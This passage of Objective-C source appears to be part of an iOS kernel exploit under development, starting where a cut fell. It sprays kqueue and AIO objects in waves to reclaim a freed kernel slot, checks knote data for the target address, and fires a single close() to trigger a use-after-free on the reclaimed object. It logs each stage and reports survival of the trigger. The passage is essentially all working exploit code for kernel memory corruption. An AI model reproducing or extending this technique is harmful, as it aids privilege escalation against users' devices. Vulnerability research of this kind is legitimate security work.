                for (int j = 0; j < nn && gotSd < 3; j++) firstSd[gotSd++] = tS[j];
            }
            p205_log([NSString stringWithFormat:@"[R-wave %d] sprayOk=%d totalSprayOk=%d sdata==W hits=%d reclaimed=%d sampleSdata=[0x%llx,0x%llx,0x%llx] (target W=0x%llx)", wave, okThisWave, nSprayOkTotal, sdataWCountTotal, reclaimedSlot, (unsigned long long)firstSd[0], (unsigned long long)firstSd[1], (unsigned long long)firstSd[2], (unsigned long long)W]);
        }

        if (reclaimedSlot >= 0) {
            /* Close/leak remaining wave fds without touching reclaimFd (keep it untouched). */
            for (int w = 0; w < WAVE; w++) {
                if (wfd[w] < 0 || wfd[w] == reclaimFd) continue;
                if (wfd[w] != -1) {
                    int totK = 0; p205_harvest_sdata(wfd[w], NULL, NULL, 0, &totK);
                    if (totK == 0) { close(wfd[w]); }
                    else { struct kevent tk[16]; struct timespec t0 = {0,0}; (void)kevent(wfd[w], NULL, 0, tk, 16, &t0); close(wfd[w]); }
                }
            }
            break;
        }

        /* Missed W this wave: recycle ALL wave kqueues cleanly to free per-proc AIO budget.
         * TestC proved non-blocking kevent + close on normal live SIGEV_KEVENT awe survives.
         * Double-check no knote on this rkq has sdata==W before touching it (extra paranoia). */
        int recycledCount = 0;
        for (int w = 0; w < WAVE; w++) {
            if (wfd[w] < 0) continue;
            int totK = 0;
            uint64_t tS[16];
            int nn = p205_harvest_sdata(wfd[w], tS, NULL, 16, &totK);
            int hasW = 0;
            for (int j = 0; j < nn; j++) if (tS[j] == W) hasW = 1;
            if (hasW) continue;   /* never touch a kqueue whose knote points at W (should have been caught above) */
            if (totK == 0) {
                close(wfd[w]);
                recycledCount++;
            } else {
                struct kevent tk[16]; struct timespec t0 = {0,0};
                int krK = kevent(wfd[w], NULL, 0, tk, 16, &t0);
                (void)krK;
                usleep(1000);
                int totAfter = 0; p205_harvest_sdata(wfd[w], NULL, NULL, 0, &totAfter);
                if (totAfter == 0) {
                    close(wfd[w]); recycledCount++;
                } else {
                    /* knote still attached after kevent — DO NOT close blindly; hold open in extra list */
                    if (nExtraHolds < 128) extraFdHolds[nExtraHolds++] = wfd[w];
                    (void)extraFdHolds;
                }
            }
        }
        (void)nExtraHolds;
        if (recycledCount < WAVE / 2 && wave < 5) {
            p205_log([NSString stringWithFormat:@"[R-wave %d] low recycle rate (%d/%d) — continuing bounded waves.", wave, recycledCount, WAVE]);
        }
    }

    p205_pin(7);
    if (reclaimedSlot < 0) {
        int keepHasWStill = p205h_count_sdata(keep, W);
        p205_log([NSString stringWithFormat:@"[R] Slot W=0x%llx NOT reclaimed after bounded waves (totalSprayOk=%d). keepHasW=%d keep=%d STILL open & untouched. Holding process (no blind exit put). Pull log before force-quit.", (unsigned long long)W, nSprayOkTotal, keepHasWStill, keep]);
        p205h_start_hold();
        if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
        return [NSString stringWithFormat:@"p205h v5: K_old live on keep but W un-reclaimed after waves (sprayOk=%d). Pull log before force-quit.", nSprayOkTotal];
    }

    /* Reclaimed: fire SINGLE f_detach-only close(keep) on live reclaimed awe W. */
    int keepHasW = p205h_count_sdata(keep, W);
    p205_log([NSString stringWithFormat:@"[PUT] W=0x%llx RECLAIMED on wave=%d slot=%d fd=%d tag=0x%llx; keepHasW=%d. Firing SINGLE close(keep)...", (unsigned long long)W, reclaimWave, reclaimedSlot, reclaimFd, (unsigned long long)reclaimTag, keepHasW]);
    close(keep); keep = -1;
    usleep(5000);
    uint64_t tS[16], tU[16];
    int nnAfter = p205_harvest_sdata(reclaimFd, tS, tU, 16, NULL);
    int ownStill = 0;
    for (int j = 0; j < nnAfter; j++) if (tS[j] == W && tU[j] == reclaimTag) ownStill++;
    p205_log([NSString stringWithFormat:@"[PUT] SURVIVED close(keep) single f_detach put on reclaimed awe W=0x%llx! Owner knote on reclaimFd=%d still attached matching tag: %d (sdata knotes on reclaimFd=%d). keep closed cleanly.", (unsigned long long)W, reclaimFd, ownStill, nnAfter]);
    p205_log(@"[DONE] Process HELD OPEN with reclaimFd + any held kqueues open — pull p205h_log.txt via USB BEFORE force-quit. hasKread=NO.");
    p205h_start_hold();
    if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
    return [NSString stringWithFormat:@"p205h v5: RECLAIMED W=0x%llx (wave %d) + SURVIVED close(keep) single put! Pull log before force-quit.", (unsigned long long)W, reclaimWave];
}

@end
